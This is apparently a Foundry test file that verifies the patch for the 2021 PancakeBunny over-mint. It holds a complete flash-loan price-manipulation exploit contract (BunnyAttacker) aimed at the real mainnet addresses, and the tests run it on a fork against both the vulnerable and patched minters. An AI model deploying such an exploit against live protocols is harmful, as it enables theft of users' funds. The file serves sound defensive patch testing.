// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.7.0 <0.9.0;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the PancakeBunny (May 2021) BUNNY over-mint.
//
// The fix (patch/fix.diff) is the one PancakeBunny shipped in BunnyMinterV2
// (commit 8dba553c, "fix vulnerabilities"): mintFor/mintForV2 no longer zap the
// performance-fee LP into BUNNY-BNB (removeLiquidity + swaps through the manipulable
// PancakeSwap pools) and price the resulting BUNNY-BNB LP. The fee goes to the
// treasury as is, and BUNNY is minted for priceCalculator.valueOfAsset(asset,
// performanceFee) — the value of the fee the vault actually paid.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled
// with the on-chain BunnyMinterV2 implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode. It is etched over the implementation behind
// the BunnyMinter proxy 0x8cB88701790F650F273c8BB2Cc4c5f439cd65219.
//
// Run: _shared/run_poc.sh 2021-05-PancakeBunny_exp --match-path test/PancakeBunny_patch.sol -vv

address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;
address constant BUNNY = 0xC9849E6fdB743d08fAeE3E34dd2D1bc69EA11a51;
address constant MINTER_IMPL = 0x819EEA71D3F93bb604816F1797D4828c90219B5D;
address constant TREASURY = 0x0989091F27708Bc92ea4cA60073e03592B94C0eE;
address constant KEEPER = 0x793074D9799DC3c6039F8056F1Ba884a73462051;

IVaultFlipToFlip constant FLIP = IVaultFlipToFlip(0x633e538EcF0bee1a18c2EDFE10C4Da0d6E71e77B);
IBunnyZap constant ZAP = IBunnyZap(0xdC2bBB0D33E0e7Dea9F5b98F46EDBaC823586a0C);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x05fF2B0DB69458A0750badebc4f9e13aDd608C7F));
Uni_Pair_V2 constant WBNBUSDTv1 = Uni_Pair_V2(0x20bCC3b8a0091dDac2d0BC30F68E6CBb97de59Cd);
Uni_Pair_V2 constant WBNBUSDTv2 = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
Uni_Pair_V2 constant WBNBBUNNY = Uni_Pair_V2(0x7Bb89460599Dbf32ee3Aa50798BBcEae2A5F7f6a);
IFortubeBank constant FORTUBE = IFortubeBank(0x0cEA0832e9cdBb5D476040D58Ea07ecfbeBB7672);

/// The DeFiHackLabs attack from test/PancakeBunny_exp.sol (inline in ContractTest there),
/// moved into its own contract so it can run against both versions. Same calls, same
/// amounts, same flash-loan chain.
contract BunnyAttacker {
    Uni_Pair_V2[] pairs;

    constructor() {
        pairs.push(Uni_Pair_V2(0x0eD7e52944161450477ee417DE9Cd3a859b14fD0)); // WBNB/CAKE
        pairs.push(Uni_Pair_V2(0x58F876857a02D6762E0101bb5C46A8c1ED44Dc16)); // WBNB/BUSD
        pairs.push(Uni_Pair_V2(0x74E4716E431f45807DCF19f284c7aA99F18a4fbc)); // WBNB/ETH
        pairs.push(Uni_Pair_V2(0x61EB789d75A95CAa3fF50ed7E47b96c132fEc082)); // WBNB/BTC
        pairs.push(Uni_Pair_V2(0x9adc6Fb78CEFA07E13E9294F150C1E8C1Dd566c0)); // WBNB/SAFEMOON
        pairs.push(Uni_Pair_V2(0xF3Bc6FC080ffCC30d93dF48BFA2aA14b869554bb)); // WBNB/BELT
        pairs.push(Uni_Pair_V2(0xDd5bAd8f8b360d76d12FdA230F8BAF42fe0022CF)); // WBNB/DOT
        IERC20(address(WBNBUSDTv2)).approve(address(FLIP), type(uint256).max);
        IERC20(USDT_TOKEN).approve(address(ROUTER), type(uint256).max);
        IERC20(WBNB_TOKEN).approve(address(ROUTER), type(uint256).max);
    }

    /// Become an earning depositor: zap 1 WBNB into the WBNB/USDT v2 LP and deposit it.
    function deposit() external payable {
        WETH9(payable(WBNB_TOKEN)).deposit{value: msg.value}();
        IERC20(WBNB_TOKEN).approve(address(ZAP), msg.value);
        ZAP.zapInToken(WBNB_TOKEN, msg.value, address(WBNBUSDTv2));
        FLIP.deposit(IERC20(address(WBNBUSDTv2)).balanceOf(address(this)));
    }

    function trigger() external {
        require(FLIP.earned(address(this)) > 0, "Nothing earned.");
        (uint256 _amount0, uint256 _amount1,) = pairs[0].getReserves();
        if (WBNB_TOKEN == pairs[0].token1()) {
            pairs[0].swap(0, _amount1 - 1, address(this), abi.encode(0, 1));
        } else {
            pairs[0].swap(_amount0 - 1, 0, address(this), abi.encode(0, 0));
        }
    }

    function pancakeCall(address, uint256 amount0, uint256 amount1, bytes calldata data) external {
        (uint256 level, uint256 asset) = abi.decode(data, (uint256, uint256));
        if (level + 1 < 7) {
            level++;
            (uint256 _amount0, uint256 _amount1,) = pairs[level].getReserves();
            if (WBNB_TOKEN == pairs[level].token1()) {
                pairs[level].swap(0, _amount1 - 1, address(this), abi.encode(level, 1));
            } else {
                pairs[level].swap(_amount0 - 1, 0, address(this), abi.encode(level, 0));
            }
        } else {
            FORTUBE.flashloan(address(this), USDT_TOKEN, 2_961_750_450_987_026_369_366_661, hex"");
        }
        uint256 retAmount = asset == 0 ? ((amount0 * 10_000) / 9975 + 1) : ((amount1 * 10_000) / 9975 + 1);
        require(IERC20(WBNB_TOKEN).balanceOf(address(this)) >= retAmount, "not making proift");
        IERC20(WBNB_TOKEN).transfer(msg.sender, retAmount);
    }

    function executeOperation(address, uint256 amount, uint256 fee, bytes calldata) external {
        exploit();
        IERC20(USDT_TOKEN).transfer(FORTUBE.controller(), amount + fee);
    }

    /// The manipulation + reward claim + dump, exactly as in the PoC.
    function exploit() public {
        manipulateAndClaim();
        uint256 bunnyBalance = IERC20(BUNNY).balanceOf(address(this)) - 1;
        (uint256 reserve0, uint256 reserve1,) = WBNBBUNNY.getReserves();
        uint256 amountOut = ROUTER.getAmountOut(bunnyBalance, reserve1, reserve0);
        IERC20(BUNNY).transfer(address(WBNBBUNNY), bunnyBalance);
        WBNBBUNNY.swap(amountOut, 0, address(this), hex"");
    }

    /// Steps 4-6 of the attack: donate zapped LP to the v2 pair, dump WBNB into v1, getReward().
    function manipulateAndClaim() public {
        uint256 wbnbAmount = IERC20(WBNB_TOKEN).balanceOf(address(this)) - 15_000e18;
        IERC20(WBNB_TOKEN).approve(address(ZAP), type(uint256).max);
        ZAP.zapInToken(WBNB_TOKEN, 15_000e18, address(WBNBUSDTv2));
        IERC20(address(WBNBUSDTv2)).transfer(address(WBNBUSDTv2), IERC20(address(WBNBUSDTv2)).balanceOf(address(this)));
        (uint256 reserve0, uint256 reserve1,) = WBNBUSDTv1.getReserves();
        uint256 amountOut = ROUTER.getAmountOut(wbnbAmount, reserve1, reserve0);
        IERC20(WBNB_TOKEN).transfer(address(WBNBUSDTv1), wbnbAmount);
        WBNBUSDTv1.swap(amountOut, 0, address(this), hex"");
        FLIP.getReward();
    }

    receive() external payable {}
}

contract PancakeBunnyPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x819eea71d3f93bb604816f1797d4828c90219b5d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_556_330);
        vm.label(MINTER_IMPL, "BunnyMinterV2 (impl)");
        vm.label(address(FLIP), "VaultFlipToFlip");
    }

    function _applyPatch() internal {
        vm.etch(MINTER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC's setup: 1 WBNB deposit, then the keeper harvests 61 blocks later.
    function _depositAndHarvest(BunnyAttacker attacker) internal {
        vm.deal(address(this), 1 ether);
        attacker.deposit{value: 1 ether}();
        vm.warp(1_655_908_339);
        vm.roll(7_556_391);
        vm.prank(KEEPER);
        (bool ok,) = address(FLIP).call(abi.encodeWithSignature("harvest()")); // returns nothing on-chain
        require(ok, "flip.harvest() fails");
        assertGt(FLIP.earned(address(attacker)), 0, "attacker must have a reward");
    }

    /// Control: the unpatched minter mints ~6.95M BUNNY and the attacker keeps WBNB + USDT.
    function test_vulnerable_exploitMintsBunnyAndProfits() public {
        BunnyAttacker attacker = new BunnyAttacker();
        _depositAndHarvest(attacker);
        uint256 supplyBefore = IERC20(BUNNY).totalSupply();
        attacker.trigger();
        uint256 minted = IERC20(BUNNY).totalSupply() - supplyBefore;
        emit log_named_decimal_uint("vulnerable: BUNNY minted (incl. 15% dev share)", minted, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", IERC20(WBNB_TOKEN).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", IERC20(USDT_TOKEN).balanceOf(address(attacker)), 18);
        assertGt(minted, 6_900_000e18, "millions of BUNNY minted");
        assertGt(IERC20(WBNB_TOKEN).balanceOf(address(attacker)), 40_000e18, "WBNB profit");
        assertGt(IERC20(USDT_TOKEN).balanceOf(address(attacker)), 3_000_000e18, "USDT profit");
    }

    /// The patched minter: the same attack cannot repay its flash loans and reverts;
    /// nothing is minted and the attacker gains nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BunnyAttacker attacker = new BunnyAttacker();
        _depositAndHarvest(attacker);
        uint256 supplyBefore = IERC20(BUNNY).totalSupply();
        uint256 bunnyPairWbnb = IERC20(WBNB_TOKEN).balanceOf(address(WBNBBUNNY));

        vm.expectRevert(bytes("not making proift"));
        attacker.trigger();

        assertEq(IERC20(BUNNY).totalSupply(), supplyBefore, "no BUNNY minted");
        assertEq(IERC20(WBNB_TOKEN).balanceOf(address(WBNBBUNNY)), bunnyPairWbnb, "WBNB/BUNNY pool keeps its WBNB");
        assertEq(IERC20(WBNB_TOKEN).balanceOf(address(attacker)), 0, "no WBNB profit");
        assertEq(IERC20(USDT_TOKEN).balanceOf(address(attacker)), 0, "no USDT profit");
    }

    /// Same manipulated state (2.31M WBNB dumped into v1, zapped LP donated to the v2 pair),
    /// funded with dealt WBNB instead of flash loans so getReward() can complete: the patched
    /// minter mints only the fee's fair value, the vulnerable one ~6.95M BUNNY.
    function test_patched_manipulatedGetRewardMintsFairAmount() public {
        uint256 unpatched = _mintedUnderManipulation(false);
        uint256 patched = _mintedUnderManipulation(true);
        emit log_named_decimal_uint("manipulated getReward, original minter: BUNNY to attacker", unpatched, 18);
        emit log_named_decimal_uint("manipulated getReward, patched minter:  BUNNY to attacker", patched, 18);
        assertGt(unpatched, 6_900_000e18);
        assertGt(patched, 0, "the fee still earns BUNNY");
        assertLt(patched, 1e18, "less than 1 BUNNY for a 1-WBNB position");
    }

    function _mintedUnderManipulation(bool patch) internal returns (uint256) {
        uint256 snap = vm.snapshotState();
        if (patch) _applyPatch();
        BunnyAttacker attacker = new BunnyAttacker();
        _depositAndHarvest(attacker);
        deal(WBNB_TOKEN, address(attacker), 2_324_792e18); // the flash-borrowed WBNB, as a plain balance
        attacker.manipulateAndClaim();
        uint256 bunny = IERC20(BUNNY).balanceOf(address(attacker));
        vm.revertToState(snap);
        return bunny;
    }

    /// The patch keeps the vault working for an honest depositor: getReward() pays the
    /// fee to the treasury and mints BUNNY for its value; withdrawAll() returns the LP.
    function test_patched_honestRewardAndWithdrawStillWork() public {
        _applyPatch();
        BunnyAttacker user = new BunnyAttacker(); // only deposit() and getReward() are used
        _depositAndHarvest(user);
        uint256 earned = FLIP.earned(address(user));
        uint256 principal = FLIP.principalOf(address(user));
        uint256 treasuryBefore = IERC20(address(WBNBUSDTv2)).balanceOf(TREASURY);
        uint256 supplyBefore = IERC20(BUNNY).totalSupply();

        vm.prank(address(user));
        FLIP.getReward();

        uint256 fee = IERC20(address(WBNBUSDTv2)).balanceOf(TREASURY) - treasuryBefore;
        uint256 userLp = IERC20(address(WBNBUSDTv2)).balanceOf(address(user));
        uint256 bunny = IERC20(BUNNY).balanceOf(address(user));
        emit log_named_uint("earned LP", earned);
        emit log_named_uint("performance fee LP sent to treasury", fee);
        emit log_named_uint("LP paid to user", userLp);
        emit log_named_decimal_uint("BUNNY minted to user", bunny, 18);
        assertGt(fee, 0, "performance fee reaches the treasury");
        assertApproxEqAbs(userLp + fee, earned, 2, "reward = user share + fee");
        assertGt(bunny, 0, "BUNNY minted for the fee");
        assertEq(IERC20(BUNNY).totalSupply() - supplyBefore, bunny + (bunny * 15) / 100, "user mint + 15% dev share");
        // valueOfAsset(fee LP) * 5 BUNNY per BNB: the fee is worth well under 1 BNB.
        assertLt(bunny, 1e18);

        vm.prank(address(user));
        (bool ok,) = address(FLIP).call(abi.encodeWithSignature("withdrawAll()"));
        assertTrue(ok, "withdrawAll works");
        assertGe(IERC20(address(WBNBUSDTv2)).balanceOf(address(user)), userLp + (principal * 9950) / 10_000, "principal back, minus <= 0.5% withdrawal fee");
        assertEq(FLIP.principalOf(address(user)), 0);
    }
}
